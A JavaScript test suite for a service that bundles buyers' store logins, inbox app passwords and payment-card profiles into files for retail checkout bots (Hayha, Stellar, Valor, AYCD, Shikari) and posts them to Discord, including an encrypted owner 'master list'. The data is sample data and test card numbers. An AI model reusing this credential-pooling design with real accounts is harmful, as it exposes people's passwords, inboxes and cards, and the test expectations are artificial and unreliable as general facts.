    const files = [yFile("Target", "target", ["Yuri One", "Yuri Two"]), yFile("Target", "target", null, "logins", tgtLogins), yFile("Target", "target", null, "imap", tgtImap),
      coFile("profiles", coCsv), coFile("aycd", JSON.stringify(coAycd)), { store: "Costco", kind: "logins", text: coLogins }, coFile("imap", coImap)];
    const s = await ySubmit(files, { name: "Sam Sample", interests: { target: ["88897898"] }, stores: [{ name: "Target", n: 2 }, { name: "Costco", n: 2 }] });
    yBatches.push(s.d.id);
    assert.equal(s.posts.length, 1);
    assert.deepEqual(s.files.map((f) => f.name), ["yuri-target-aycd.json", "yuri-target-shikari.csv", "yuri-target-logins.txt", "yuri-target-imap.txt",
      "yuri-target-shikari-skus.txt", "yuri-target-valor-skus.txt", "yuri-costco-profile-hayha.Hayha", "yuri-costco-logins.txt", "yuri-costco-profile-stellar.json", "yuri-costco-profile-valor.json"],
      "Costco goes Hayha, logins, Stellar, Valor (Valor added 2026-12-29); no Costco Shikari CSV or imap file; Target's still there");
    const hay = s.files.find((f) => f.name.endsWith("-hayha.Hayha"));
    assert.equal(hayhaFixed(hay.text), coHayha("Sam Q Sample", true), "exactly as the page's HayhaAIO 2.0 export, with the app's name on card and Only one checkout");
    assert.ok(!hay.text.endsWith("\n"), "no line break at the end");
    assert.match(hay.type, /^application\/octet-stream/);
    // Costco's Stellar file in its AYCD list's place: exactly as the page's StellarAIO export, with the app's name on card and
    // Only one checkout, a JSON list with 2-space indents and no line break at the end; no Costco AYCD file goes.
    const st = s.files.find((f) => f.name === "yuri-costco-profile-stellar.json");
    assert.equal(st.text, coStellar("Sam Q Sample", true), "as the page's StellarAIO export");
    assert.ok(!st.text.endsWith("\n") && st.text.startsWith("[\n  {\n    \"profileName\": "), "Stellar's layout");
    assert.match(st.type, /^application\/json/);
    // Costco's Valor file beside the Stellar file (2026-12-29): exactly as the page's Export profiles → Valor, with the app's
    // name on card and Only one checkout, an object keyed by a UUID per profile, 2-space indents and no line break at the end.
    const vl = s.files.find((f) => f.name === "yuri-costco-profile-valor.json");
    assert.equal(valorFixed(vl.text), coValor("Sam Q Sample", true), "as the page's Valor export");
    assert.ok(!vl.text.endsWith("\n") && vl.text.startsWith("{\n  \""), "Valor's layout");
    assert.match(vl.type, /^application\/json/);
    assert.ok(!s.files.some((f) => /costco.*aycd/.test(f.name)), "no Costco AYCD list");
    assert.equal(s.files.find((f) => f.name === "yuri-target-aycd.json").text.includes('"onlyCheckoutOnce"'), true, "Target's AYCD list as before");
    assert.deepEqual(s.files.filter((f) => /-(logins|imap)\.txt$/.test(f.name)).map((f) => [f.name, f.text]),
      [["yuri-target-logins.txt", tgtLogins], ["yuri-target-imap.txt", tgtImap], ["yuri-costco-logins.txt", coLogins4]],
      "Target's as sent; Costco's logins with each line's inbox");
    assert.equal(shikariOf(s).length, 1, "only Target's Shikari CSV");
    const m = s.posts[0].content;
    assert.ok(m.startsWith(`📦 **4 slots** from **@yuri** · license …${yuriKey.slice(-4)}\nTarget 2 · Costco 2\n`), m);
    assert.ok(m.includes(`\n-# Per store: its profiles for AYCD (.json) and Shikari (.csv), Costco's for Hayha (.Hayha), Stellar (.json) and Valor (.json), with its logins (email:password, .txt; Costco's as ${CO_LINE}) in the same order, and the inbox access for its slots on the buyer's own accounts (email:app password, .txt).\n⏳ **Pending your approval** · [Approve or decline](`), m);
    for (const x of [...Y_PW, "Costco-Pw-1"]) assert.ok(!m.includes(x), "never in the message: " + x);
  });
  await test("Costco: a batch of only Costco says Stellar and Hayha, and its logins' format; its bytes are what's posted (the Stellar, Hayha and logins files as they are, never the imap file)", async () => {
    // From a page before 1.9.147: no imap file, so every line's inbox fields are empty.
    const s = await ySubmit([coFile("profiles", coCsv), coFile("aycd", JSON.stringify(coAycd)), { store: "Costco", kind: "logins", text: coLogins }], { name: "Sam Sample", stores: [{ name: "Costco", n: 2 }] });
    yBatches.push(s.d.id);
    assert.deepEqual(s.files.map((f) => f.name), ["yuri-costco-profile-hayha.Hayha", "yuri-costco-logins.txt", "yuri-costco-profile-stellar.json", "yuri-costco-profile-valor.json"]);
    assert.equal(s.files[1].text, "sam.c1@example.com:::Costco-Pw-1::::::\r\nsam.c2@example.com:::Costco-Pw-2::::::");
    assert.ok(s.posts[0].content.includes(`\n-# Per store: its profiles for Hayha (.Hayha), Stellar (.json) and Valor (.json), with its logins (${CO_LINE}, .txt) in the same order.\n`), s.posts[0].content);
    // With its imap file (1.9.147–1.9.158): the same message (no inbox access file goes), and the imap file not counted.
    const t = await ySubmit([coFile("profiles", coCsv), coFile("aycd", JSON.stringify(coAycd)), { store: "Costco", kind: "logins", text: coLogins }, coFile("imap", coImap)],
      { name: "Sam Sample", stores: [{ name: "Costco", n: 2 }] });
    yBatches.push(t.d.id);
    assert.deepEqual(t.files.map((f) => f.name), ["yuri-costco-profile-hayha.Hayha", "yuri-costco-logins.txt", "yuri-costco-profile-stellar.json", "yuri-costco-profile-valor.json"]);
    assert.equal(t.files[1].text, coLogins4);
    assert.ok(t.posts[0].content.includes(`\n-# Per store: its profiles for Hayha (.Hayha), Stellar (.json) and Valor (.json), with its logins (${CO_LINE}, .txt) in the same order.\n`), t.posts[0].content);
    const subs = (await (await admin("/admin/submissions")).json()).submissions;
    for (const x of [s, t]) assert.equal(subs.find((y) => y.id === x.d.id).bytes, x.files.reduce((n, f) => n + f.text.length, 0));
  });
  await test("Costco: from a page before 1.9.87 (no AYCD list) the Hayha and Stellar files have the billing name on the card, no Only one checkout, and billing-is-shipping by the addresses", async () => {
    // Older apps: no storeKey (the store's name says Costco), and no AYCD list.
    for (const co of [{ store: "Costco" }, { store: "Costco", storeKey: "costco" }, { store: "costco", storeKey: "other:costco" }]) {
      const s = await ySubmit([{ ...co, kind: "profiles", text: coCsv }], { name: "Sam Sample", stores: [{ name: co.store, n: 2 }] });
      yBatches.push(s.d.id);
      assert.deepEqual(s.files.map((f) => f.name), ["yuri-costco-profile-hayha.Hayha", "yuri-costco-profile-stellar.json", "yuri-costco-profile-valor.json"], JSON.stringify(co));
      assert.equal(hayhaFixed(s.files[0].text), coHayha("Sam Sample", false), JSON.stringify(co));
      assert.equal(s.files[1].text, coStellar("Sam Sample", false), JSON.stringify(co) + ": the type by the card's number");
      assert.equal(valorFixed(s.files[2].text), coValor("Sam Sample", false), JSON.stringify(co) + ": Valor's type by the card's number too");
      assert.ok(s.posts[0].content.includes("\n-# Per store: its profiles for Hayha (.Hayha), Stellar (.json) and Valor (.json).\n"), s.posts[0].content);
    }
    // Pokémon Center, Walmart and a store typed as something else keep their Shikari CSV.
    const s = await ySubmit([yFile("Walmart", "walmart", ["Yuri W2"]), yFile("Costco Wholesale", "other:costco wholesale", ["Yuri X2"])], { stores: [{ name: "Walmart", n: 1 }, { name: "Costco Wholesale", n: 1 }] });
    yBatches.push(s.d.id);
    assert.deepEqual(s.files.map((f) => f.name), ["yuri-walmart-aycd.json", "yuri-walmart-shikari.csv", "yuri-costco-wholesale-aycd.json", "yuri-costco-wholesale-shikari.csv"]);
  });

  console.log("\nCostco's logins with their inbox access (2026-11-19)");
  // The owner, with a screenshot of a batch's costco-logins.txt: "change costco-logins to
  // email:::password:::imapemail:::apppassword format"; asked, they chose to drop Costco's imap file. Page 1.9.159 writes the
  // lines so (fmt "imap4") and sends Costco no imap file; from an older page each email:password line takes the first line of
  // the Costco imap file it sent (1.9.147–1.9.158) whose email is the login's mailbox, else empty inbox fields, and that imap
  // file isn't posted. Every other store's files are as they were. Sent with cora's license. Sample data only.
  let coraKey;
  const cSubmit = (files, extra = {}) => ySubmit(files, { key: coraKey, name: "Cora", ...extra });
  const cSend = (files, extra = {}) => ySend(files, { key: coraKey, name: "Cora", ...extra });
  const coNames = (n) => Array.from({ length: n }, (_, i) => `Co N${i + 1}`);
  const coLog = (text, o = {}) => ({ store: "Costco", kind: "logins", text, ...o });
  const coText = (s) => (s.files.find((f) => f.name === "cora-costco-logins.txt") || {}).text;
  await test("Costco logins: a license for these tests", async () => { coraKey = await newKey("cora"); });
  await test("Costco logins: from a page before 1.9.159, each email:password line takes the first imap line of its mailbox (the same address, a +tag, Gmail's dots and googlemail.com, any case, two logins on one inbox), else none", async () => {
    const logins = ["same.addr@example.com:Pw-1", "kim+costco@example.com:Pw-2", "J.Doe.Sample+co@gmail.com:Pw-3", "UPPER@EXAMPLE.COM:Pw:4",
      "share+a@example.org:Pw-5", "share+b@example.org:Pw-6", "lonely@example.com:Pw-7", "dot.ted@example.net:Pw-8"].join("\r\n");
    const imap = ["same.addr@example.com:app-one", "Same.Addr@Example.com:app-later", "kim@example.com:app two", "jdoesample@googlemail.com:app-3",
      "upper@example.com:app:4", "share@example.org:app-6", "dotted@example.net:app-8"].join("\r\n");
    // Sent with the imap file before the logins file, as an order the worker puts right.
    const s = await cSubmit([yFile("Costco", "costco", coNames(8)), coFile("imap", imap), coLog(logins)], { stores: [{ name: "Costco", n: 8 }] });
    assert.deepEqual(s.files.map((f) => f.name), ["cora-costco-profile-hayha.Hayha", "cora-costco-logins.txt", "cora-costco-profile-stellar.json", "cora-costco-profile-valor.json"], "no imap file");
    assert.equal(coText(s), [
      "same.addr@example.com:::Pw-1:::same.addr@example.com:::app-one",      // the first line for that mailbox
      "kim+costco@example.com:::Pw-2:::kim@example.com:::app two",           // a +tag
      "J.Doe.Sample+co@gmail.com:::Pw-3:::jdoesample@googlemail.com:::app-3",   // Gmail's dots, googlemail.com, any case
      "UPPER@EXAMPLE.COM:::Pw:4:::upper@example.com:::app:4",                // a password after the first colon, either side
      "share+a@example.org:::Pw-5:::share@example.org:::app-6",              // two logins on one inbox
      "share+b@example.org:::Pw-6:::share@example.org:::app-6",
      "lonely@example.com:::Pw-7::::::",                                     // no inbox for it
      "dot.ted@example.net:::Pw-8::::::",                                    // dots count outside Gmail
    ].join("\r\n"));
    assert.ok(s.posts[0].content.includes("\n-# Per store: its profiles for Hayha (.Hayha), Stellar (.json) and Valor (.json), with its logins (email:::password:::imap email:::app password, .txt) in the same order.\n"), s.posts[0].content);
    for (const x of ["app-one", "Pw-1", "lonely@example.com"]) assert.ok(!s.posts[0].content.includes(x), "never in the message: " + x);
    // With no imap file at all (a page before 1.9.147), and LF line breaks with one at the end, kept as they are.
    const t = await cSubmit([yFile("Costco", "costco", coNames(2)), coLog("one.co@example.com:Pw-1\ntwo.co@example.com:Pw-2\n")], { stores: [{ name: "Costco", n: 2 }] });
    assert.deepEqual(t.files.map((f) => f.name), ["cora-costco-profile-hayha.Hayha", "cora-costco-logins.txt", "cora-costco-profile-stellar.json", "cora-costco-profile-valor.json"]);
    assert.equal(coText(t), "one.co@example.com:::Pw-1::::::\ntwo.co@example.com:::Pw-2::::::\n");
  });
  await test("Costco logins: from page 1.9.159 (fmt imap4) they go byte for byte, empty inbox fields too; a line without ::: (as an assigned account's) gets its inbox; Target's imap file in the batch still goes, Costco's never", async () => {
    const four = `one.co@example.com:::Co-Pw-1:::inbox.co@example.com:::${Y_PW[0]}\r\ntwo.co@example.com:::Co:Pw:2::::::\r\nthree+x@gmail.com:::Co Pw 3:::three@gmail.com:::${Y_PW[3]}`;
    const files = [yFile("Target", "target", ["Yuri One", "Yuri Two"]), yFile("Target", "target", null, "logins", tgtLogins), yFile("Target", "target", null, "imap", tgtImap),
      yFile("Costco", "costco", coNames(3)), coLog(four, { fmt: "imap4" })];
    const s = await cSubmit(files, { stores: [{ name: "Target", n: 2 }, { name: "Costco", n: 3 }] });
    assert.deepEqual(s.files.map((f) => f.name), ["cora-target-aycd.json", "cora-target-shikari.csv", "cora-target-logins.txt", "cora-target-imap.txt",
      "cora-costco-profile-hayha.Hayha", "cora-costco-logins.txt", "cora-costco-profile-stellar.json", "cora-costco-profile-valor.json"]);
    assert.equal(coText(s), four, "exactly as sent");
    assert.deepEqual(s.files.filter((f) => f.name.startsWith("cora-target-") && f.name.endsWith(".txt")).map((f) => f.text), [tgtLogins, tgtImap], "Target's as before");
    assert.ok(s.posts[0].content.includes("\n-# Per store: its profiles for AYCD (.json) and Shikari (.csv), Costco's for Hayha (.Hayha), Stellar (.json) and Valor (.json), with its logins (email:password, .txt; Costco's as email:::password:::imap email:::app password) in the same order, and the inbox access for its slots on the buyer's own accounts (email:app password, .txt).\n"), s.posts[0].content);
    // A line without ::: (assignAccounts adds email:password ones) is written the same way, and a Costco imap file (which page
    // 1.9.159 never sends) gives it its inbox and isn't posted; the lines already written stay as they are.
    const t = await cSubmit([yFile("Costco", "costco", coNames(4)), coLog(four + "\r\nadded@example.com:Added-Pw", { fmt: "imap4" }),
      coFile("imap", `added@example.com:${Y_PW[1]}\r\none.co@example.com:another-app-pw`)], { stores: [{ name: "Costco", n: 4 }] });
    assert.deepEqual(t.files.map((f) => f.name), ["cora-costco-profile-hayha.Hayha", "cora-costco-logins.txt", "cora-costco-profile-stellar.json", "cora-costco-profile-valor.json"]);
    assert.equal(coText(t), `${four}\r\nadded@example.com:::Added-Pw:::added@example.com:::${Y_PW[1]}`);
    assert.ok(!t.files.some((f) => f.text.includes("another-app-pw")));
  });
  await test("Costco logins: with Pokémon Center, its imap file goes and Costco's doesn't; a store typed as Costco Wholesale keeps email:password", async () => {
    const s = await cSubmit([yFile("Pokémon Center", "pokemoncenter", ["Yuri Four"]), yFile("Pokémon Center", "pokemoncenter", null, "imap", pcImap),
      yFile("Costco", "costco", coNames(2)), coLog(coLogins), coFile("imap", coImap)], { stores: [{ name: "Pokémon Center", n: 1 }, { name: "Costco", n: 2 }] });
    assert.deepEqual(s.files.map((f) => f.name), ["cora-pokemon-center-aycd.json", "cora-pokemon-center-shikari.csv", "cora-pokemon-center-imap.txt",
      "cora-costco-profile-hayha.Hayha", "cora-costco-logins.txt", "cora-costco-profile-stellar.json", "cora-costco-profile-valor.json"]);
    assert.deepEqual([s.files[2].text, coText(s)], [pcImap, coLogins4]);
    assert.ok(s.posts[0].content.includes("\n-# Per store: its profiles for AYCD (.json) and Shikari (.csv), Costco's for Hayha (.Hayha), Stellar (.json) and Valor (.json), with its logins (email:::password:::imap email:::app password, .txt) in the same order (none for Pokémon Center), and the inbox access for its slots on the buyer's own accounts (email:app password, .txt).\n"), s.posts[0].content);
    const w = await cSubmit([yFile("Costco Wholesale", "other:costco wholesale", ["Yuri X3"]), coLog("x3.cw@example.com:Cw-Pw", { store: "Costco Wholesale" }),
      yFile("Costco Wholesale", "other:costco wholesale", null, "imap", `x3.cw@example.com:${Y_PW[0]}`)], { stores: [{ name: "Costco Wholesale", n: 1 }] });
    assert.deepEqual(w.files.map((f) => [f.name, f.name.endsWith(".txt") ? f.text : ""]), [["cora-costco-wholesale-aycd.json", ""], ["cora-costco-wholesale-shikari.csv", ""],
      ["cora-costco-wholesale-logins.txt", "x3.cw@example.com:Cw-Pw"], ["cora-costco-wholesale-imap.txt", `x3.cw@example.com:${Y_PW[0]}`]]);
    assert.ok(w.posts[0].content.includes("\n-# Per store: its profiles for AYCD (.json) and Shikari (.csv), with its logins (email:password, .txt) in the same order, and the inbox access for its slots on the buyer's own accounts (email:app password, .txt).\n"), w.posts[0].content);
  });
  await test("Costco logins: Costco's imap file isn't one of Discord's 10 a message, nor in the batch's bytes", async () => {
    // Walmart's 3 files, Target's 3 and Costco's 4 (Hayha, logins, Stellar, Valor): one message of 10, where Costco's imap
    // file would have made an 11th.
    const files = [yFile("Walmart", "walmart", ["Yuri W5"]), yFile("Walmart", "walmart", null, "logins", "w5.walmart@example.com:Store-Pw"),
      yFile("Target", "target", ["Yuri T5"]), yFile("Target", "target", null, "logins", "t5.target@example.com:Store-Pw"),
      yFile("Costco", "costco", coNames(2)), coLog(coLogins), coFile("imap", coImap)];
    const s = await cSubmit(files);
    assert.equal(s.posts.length, 1);
    assert.deepEqual(s.files.map((f) => f.name), ["cora-walmart-aycd.json", "cora-walmart-shikari.csv", "cora-walmart-logins.txt",
      "cora-target-aycd.json", "cora-target-shikari.csv", "cora-target-logins.txt", "cora-costco-profile-hayha.Hayha", "cora-costco-logins.txt", "cora-costco-profile-stellar.json", "cora-costco-profile-valor.json"]);
    assert.equal(coText(s), coLogins4);
    // The same batch without Costco's imap file: its bytes differ only by what that file put in its logins file.
    const t = await cSubmit(files.slice(0, -1));
    assert.equal(t.files.length, 10);
    const subs = (await (await admin("/admin/submissions")).json()).submissions, bytes = (x) => subs.find((y) => y.id === x.d.id).bytes;
    assert.equal(bytes(s) - bytes(t), coText(s).length - coText(t).length);
  });
  await test("Costco logins: a long text is answered at once (read with indexOf, never a regex that backtracks); only a store's slots' worth of lines are rewritten", async () => {
    const co = yFile("Costco", "costco", ["Co One"]), im = coFile("imap", `a@b.co:${Y_PW[0]}`);
    // A logins file isn't checked, so these go through (200); JSON's escapes keep each body under the 4 MB cap.
    for (const [what, text, check] of [
      ["line breaks, then a letter", "\n".repeat(1_900_000) + "x", (o) => o === "\n".repeat(1_900_000) + "x:::::::::"],
      ["CRLFs, then a letter", "\r\n".repeat(900_000) + "x", (o) => o === "\r\n".repeat(900_000) + "x:::::::::"],
      ["one long line of colons", "a@b.co:" + ":".repeat(3_000_000), (o) => o === `a@b.co:::${":".repeat(3_000_000)}:::a@b.co:::${Y_PW[0]}`],
      ["many short lines", "a@b.co:p\r\n".repeat(40_000), (o) => o === `a@b.co:::p:::a@b.co:::${Y_PW[0]}\r\n`.repeat(500) + "a@b.co:p\r\n".repeat(39_500)],
    ]) {
      const at = Date.now(), r = await cSend([co, coLog(text), im]), ms = Date.now() - at;
      assert.equal(r.status, 200, what + ": " + (r.status === 200 ? "" : await r.text()));
      assert.ok(ms < 3000, `${what}: answered in ${ms} ms`);
      const post = webhookPosts.findLast((m) => m.files.some((f) => f.name === "cora-costco-logins.txt"));
      assert.ok(check(post.files.find((f) => f.name === "cora-costco-logins.txt").text), what);
    }
    // Its imap file is checked as any store's: a long one is refused at once.
    for (const [what, text] of [["line breaks, then a letter", "\n".repeat(400000) + "x"], ["a dotted domain with no colon", "a@" + "a.".repeat(200000)]]) {
      const at = Date.now(), r = await cSend([co, coLog("a@b.co:p"), coFile("imap", text)]), ms = Date.now() - at;
      assert.equal(r.status, 400, what);
      assert.deepEqual(await r.json(), { error: "files" }, what);
      assert.ok(ms < 3000, `${what}: refused in ${ms} ms`);
    }
  });
  await test("Costco logins: a Costco imap file that isn't email:app password lines, has more lines than its slots, or comes twice is still refused (400 files)", async () => {
    const co = yFile("Costco", "costco", coNames(2)), lg = coLog(coLogins);
    for (const files of [[co, lg, coFile("imap", "not-an-email:pw")], [co, lg, coFile("imap", "sam.c1@example.com:")],
      [co, lg, coFile("imap", `a@example.com:pw\r\nb@example.com:pw\r\nc@example.com:pw`)], [co, lg, coFile("imap", coImap), coFile("imap", coImap)],
      [co, lg, coFile("imap", coImap, { storeKey: "other:costco" })]]) {
      const before = webhookPosts.length, r = await cSend(files);
      assert.equal(r.status, 400, JSON.stringify(files.map((f) => [f.kind, f.storeKey, f.text.slice(0, 40)])));
      assert.deepEqual(await r.json(), { error: "files" });
      assert.equal(webhookPosts.length, before, "nothing posted");
    }
  });

  console.log("\nCostco's Stellar file (2026-12-12)");
  // Its card types, states, phones and rows, sent with cora's license. Sample data and test card numbers only.
  await test("Costco's Stellar file: the card type from the page's AYCD list (a RedCard as Visa; JCB and any other as none, never Object's own), else by the number; states named in any case as codes; another country's phone as its digits; empty rows left out", async () => {
    const rows = [
      ["Red Card", "Riley", "Red", "red.co@example.com", "612-555-0142", "4000056655665556", "1", "2032", "4321", "5 Target Way", "", "Minneapolis", "minnesota", "55403", "US", "Riley", "Red", "5 Target Way", "", "Minneapolis", "minnesota", "55403", "US"],
      ["Jay JCB", "Jay", "Sample", "jcb.co@example.com", "+44 20 7946 0958", "3530111333300000", "12", "30", "045", "1 High St", "", "London", "", "SW1A 1AA", "GB", "Jay", "Sample", "1 High St", "", "London", "", "SW1A 1AA", "GB"],
      ["Dee Discover", "Dee", "Sample", "dee.co@example.com", "5125550103", "6011111111111117", "09", "2029", "111", "3 Sample St", "", "Austin", "Texas", "78701", "US", "Dee", "Sample", "3 Sample St", "", "Austin", "Texas", "78701", "US"],
      ["Mo MC", "Mo", "Sample", "mo.co@example.com", "5125550104", "2223003122003222", "10", "2031", "222", "4 Sample St", "", "Quebec City", "Quebec", "G1R 4P5", "CA", "Mo", "Sample", "4 Sample St", "", "Quebec City", "Quebec", "G1R 4P5", "CA"],
      ["Odd Type", "Odd", "Sample", "odd.co@example.com", "5125550105", "4111111111111111", "05", "2027", "333", "5 Sample St", "", "Austin", "TX", "78701", "US", "Odd", "Sample", "5 Sample St", "", "Austin", "TX", "78701", "US"],
      ["No Card", "Nora", "None", "nora.co@example.com", "5125550106", "", "", "", "", "6 Sample St", "", "Austin", "TX", "78701", "US", "Nora", "None", "6 Sample St", "", "Austin", "TX", "78701", "US"],
    ];
    const csv = slotHead + "\r\n" + rows.map((r) => r.map(cellT).join(",")).join("\r\n");
    // The page's AYCD list (1.9.87+): its name on card, card type and Only one checkout (true only when it's true).
    const pd = (nameOnCard, cardType, onlyCheckoutOnce) => ({ paymentDetails: { nameOnCard, cardType }, sameBillingAndShippingAddress: true, onlyCheckoutOnce });
    const list = [pd("R RED", "RedCard", true), pd("Jay Sample", "JCB", false), pd("Dee Sample", "Discover", true), pd("Mo Sample", "MasterCard", false),
      pd("Odd Sample", "constructor", "yes"), pd("Nora None", "", false)];
    const addr = (r, state) => sa(r[1], r[2], r[14], r[9], r[10], state, r[11], r[13]);
    const one = (r, state, phone, payment, once) => ({ profileName: r[0], email: r[3], phone, shipping: addr(r, state), billingAsShipping: true, oneCheckoutPerProfile: once, billing: addr(r, state), payment });
    const pay = (cardName, cardType, cardNumber, cardMonth, cardYear, cardCvv) => ({ cardName, cardType, cardNumber, cardMonth, cardYear, cardCvv });
    const want = (app) => JSON.stringify([
      one(rows[0], "MN", "6125550142", pay(app ? "R RED" : "Riley Red", "Visa", "4000056655665556", "01", "32", "4321"), app),
      one(rows[1], "", "442079460958", pay("Jay Sample", "", "3530111333300000", "12", "30", "045"), false),
      one(rows[2], "TX", "5125550103", pay("Dee Sample", "Discover", "6011111111111117", "09", "29", "111"), app),
      one(rows[3], "QC", "5125550104", pay("Mo Sample", "MasterCard", "2223003122003222", "10", "31", "222"), false),
      one(rows[4], "TX", "5125550105", pay("Odd Sample", app ? "" : "Visa", "4111111111111111", "05", "27", "333"), false),
      one(rows[5], "TX", "5125550106", pay("Nora None", "", "", "", "", ""), false),
    ], null, 2);
    const s = await cSubmit([coFile("profiles", csv), coFile("aycd", JSON.stringify(list))], { stores: [{ name: "Costco", n: 6 }] });
    assert.deepEqual(s.files.map((f) => f.name), ["cora-costco-profile-hayha.Hayha", "cora-costco-profile-stellar.json", "cora-costco-profile-valor.json"]);
    assert.equal(s.files[1].text, want(true));
    assert.ok(s.posts[0].content.includes("\n-# Per store: its profiles for Hayha (.Hayha), Stellar (.json) and Valor (.json).\n"), s.posts[0].content);
    // A page before 1.9.87 (no list), with an empty row after the slots: the type by the card's number, the billing name.
    const t = await cSubmit([coFile("profiles", csv + "\r\n,,,\r\n")], { stores: [{ name: "Costco", n: 6 }] });
    assert.deepEqual(t.files.map((f) => f.name), ["cora-costco-profile-hayha.Hayha", "cora-costco-profile-stellar.json", "cora-costco-profile-valor.json"]);
    assert.equal(t.files[1].text, want(false));
    for (const x of [s, t]) assert.equal(JSON.parse(x.files[0].text).length, 6, "the Hayha file has the same rows");
  });
  await test("Costco's Stellar file: two Costco groups with one name and no key (an app before 1.9.58, a store typed Costco beside its own) each get their own rows", async () => {
    const one = slotHead + "\r\n" + [coRows[0]].map((r) => r.map(cellT).join(",")).join("\r\n");
    const two = slotHead + "\r\n" + [coRows[1]].map((r) => r.map(cellT).join(",")).join("\r\n");
    const s = await cSubmit([{ store: "Costco", kind: "profiles", text: one }, { store: "Costco", kind: "profiles", text: two }], { stores: [{ name: "Costco", n: 2 }] });
    const st = s.files.filter((f) => f.name.endsWith("-profile-stellar.json")).map((f) => JSON.parse(f.text).map((x) => x.profileName));
    const hy = s.files.filter((f) => f.name.endsWith("-profile-hayha.Hayha")).map((f) => JSON.parse(f.text).map((x) => x.name));
    assert.deepEqual(st, [["Sam C1"], ["Sam C2"]], "each group's Stellar file has its own rows");
    assert.deepEqual(hy, st, "as its Hayha file does");
  });

  console.log("\nThe owner's master list (2026-12-12, Costco)");
  // The owner: "every time a buyer pull a profile back or submits a new profile then a new master list is automatically created
  // and be send to my discord"; built in the owner's FAFO, approved slots only, Costco first. This worker keeps each Costco batch
  // sealed for the owner's collecting key and can't read it: the test holds the key's private half to open what it keeps.
  const mkPair = await crypto.subtle.generateKey({ name: "ECDH", namedCurve: "P-256" }, true, ["deriveBits"]);
  const mkRaw = new Uint8Array(await crypto.subtle.exportKey("raw", mkPair.publicKey));
  const mkPub = b64u(mkRaw);
  const mkOpen = async (code) => {
    const [tag, e, i, c] = code.split(".");
    assert.equal(tag, "PVSUB1");
    const epk = Buffer.from(e, "base64url");
    const pub = await crypto.subtle.importKey("raw", epk, { name: "ECDH", namedCurve: "P-256" }, false, []);
    const bits = await crypto.subtle.deriveBits({ name: "ECDH", public: pub }, mkPair.privateKey, 256);
    const hk = await crypto.subtle.importKey("raw", bits, "HKDF", false, ["deriveKey"]);
    const key = await crypto.subtle.deriveKey({ name: "HKDF", hash: "SHA-256", salt: epk, info: new TextEncoder().encode("profile-vault-submission-v1") },
      hk, { name: "AES-GCM", length: 256 }, false, ["decrypt"]);
    return JSON.parse(new TextDecoder().decode(await crypto.subtle.decrypt({ name: "AES-GCM", iv: Buffer.from(i, "base64url") }, key, Buffer.from(c, "base64url"))));
  };
  // The same seal a buyer's FAFO makes for a backfill.
  const mkSeal = async (payload, pubB64 = mkPub) => {
    const ECDH = { name: "ECDH", namedCurve: "P-256" };
    const pub = await crypto.subtle.importKey("raw", Buffer.from(pubB64, "base64url"), ECDH, false, []);
    const eph = await crypto.subtle.generateKey(ECDH, true, ["deriveBits"]);
    const epk = new Uint8Array(await crypto.subtle.exportKey("raw", eph.publicKey));
    const bits = await crypto.subtle.deriveBits({ name: "ECDH", public: pub }, eph.privateKey, 256);
    const hk = await crypto.subtle.importKey("raw", bits, "HKDF", false, ["deriveKey"]);
    const key = await crypto.subtle.deriveKey({ name: "HKDF", hash: "SHA-256", salt: epk, info: new TextEncoder().encode("profile-vault-submission-v1") },
      hk, { name: "AES-GCM", length: 256 }, false, ["encrypt"]);
    const iv = crypto.getRandomValues(new Uint8Array(12));
    const ct = new Uint8Array(await crypto.subtle.encrypt({ name: "AES-GCM", iv }, key, new TextEncoder().encode(JSON.stringify(payload))));
    return "PVSUB1." + [b64u(epk), b64u(iv), b64u(ct)].join(".");
  };
  const mkHex = (s) => crypto.subtle.digest("SHA-256", new TextEncoder().encode(s)).then((h) => Buffer.from(h).toString("hex"));
  const mkStatus = async (key = bobKey, w = true) => { const r = await getAuth("/master/status" + (w ? "?w=1" : ""), key); return r.ok ? r.json() : r.status; };
  const mkFeed = async (key = bobKey) => { const r = await getAuth("/master/feed", key); return r.ok ? r.json() : r.status; };
  const mkRows = () => dbRows("SELECT id, kind, ok, slots, label, key_pub FROM master_items ORDER BY created_at");
  const mkFiles = (n = "") => [
    { name: "master-costco-logins.txt", text: "sam.c1@example.com:::Costco-Pw-1::::::" + n },
    { name: "master-costco-profile-stellar.json", text: "[]" + n },
    { name: "master-costco-profile-hayha.Hayha", text: "[]" },
    { name: "master-costco-accounts-stellar.csv", text: "email;password\r\nsam.c1@example.com;Costco-Pw-1" },
    { name: "master-costco-imap-stellar.csv", text: "host;email;password;name;status" },
  ];
  let miaKey, miaHash, mkLink, mkBatchA, mkBatchB;
  const coSend = (key, name = "Sam Sample", extra = {}) => ySubmit([coFile("profiles", coCsv), coFile("aycd", JSON.stringify(coAycd), { app: true }),
    { store: "Costco", kind: "logins", text: coLogins }, coFile("imap", coImap)], { key, name, stores: [{ name: "Costco", n: 2 }], ...extra });
  await test("master list: only the owner's FAFO (the one that sends order alerts) reads it; on once its collecting key is confirmed", async () => {
    miaKey = await newKey("mia");
    miaHash = dbRows(`SELECT key_hash FROM licenses WHERE username = 'mia' ORDER BY rowid DESC LIMIT 1`)[0].key_hash;
    assert.equal(await mkStatus(miaKey), 403, "a buyer");
    assert.equal(await mkStatus("PVLT-0000-0000-0000-0000"), 401);
    assert.equal(await mkFeed(miaKey), 403);
    assert.equal((await slots("/master/post", miaKey, { files: mkFiles(), upTo: 1, slots: 0, buyers: 0 })).status, 403);
    assert.equal((await slots("/master/on", miaKey, { on: false })).status, 403);
    const before = webhookPosts.length;
    const r = await (await slots("/submit/key", bobKey, { pub: mkPub, name: "Owner" })).json();
    assert.equal(r.status, "pending");
    mkLink = keyLink((await waitPost(before, "the master-list key's post")).content);
    assert.match(await (await keyPost(mkLink, "confirm")).text(), /Confirmed/);
    assert.equal((await getJson("/submit/key")).pub, mkPub);
    const st = await mkStatus();
    assert.equal(st.on, true); assert.equal(st.off, false); assert.equal(st.pub, mkPub); assert.equal(st.keyId, r.keyId);
    assert.ok(st.since > 0 && st.now >= st.since, "it notes when it began");
    assert.equal(typeof st.changedAt, "number"); assert.ok(Array.isArray(st.waiting));
    assert.equal((await mkStatus(bobKey, false)).waiting, undefined, "who it's waiting on only when asked (?w=1)");
  });
  await test("master list: a Costco batch is kept sealed for the owner's key (never readable here), and counts once approved", async () => {
    const s = await coSend(miaKey);
    mkBatchA = s.d.id;
    const row = mkRows().find((x) => x.id === mkBatchA);
    assert.ok(row, "kept");
    assert.deepEqual([row.kind, row.ok, row.slots, row.label, row.key_pub], ["batch", 0, 2, "@mia", mkPub]);
    const sealed = dbRows(`SELECT sealed FROM master_items WHERE id = '${mkBatchA}'`)[0].sealed;
